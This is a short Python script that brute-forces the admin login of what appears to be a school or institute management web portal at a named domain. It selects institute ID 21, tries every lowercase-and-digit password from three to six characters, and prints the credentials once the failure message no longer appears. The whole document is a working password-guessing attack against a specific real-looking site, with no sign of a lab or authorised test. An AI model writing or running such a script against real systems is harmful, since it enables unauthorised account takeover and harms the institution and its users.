import itertools
import string
import requests

# === CONFIG ===
base_url = "https://teams.ac.in"
school_id = "21"
username = "admin"  # OR loop from list if needed
failure_text = "Incorrect username or password!"

min_length = 3
max_length = 6  # set higher like 8 for deeper brute-force

characters = string.ascii_lowercase + string.digits  # a-z + 0–9

session = requests.Session()
session.post(f"{base_url}/index.php?r=site/select-inst", data={"institute_id": school_id})

def try_login(user, pwd):
    response = session.post(
        f"{base_url}/index.php?r=site/login",
        data={
            "LoginForm[username]": user,
            "LoginForm[password]": pwd
        }
    )
    if failure_text not in response.text:
        print(f"[✅] FOUND: {user} / {pwd}")
        exit()
    else:
        print(f"[❌] {user} / {pwd}")

for length in range(min_length, max_length + 1):
    for combo in itertools.product(characters, repeat=length):
        password = ''.join(combo)
        try_login(username, password)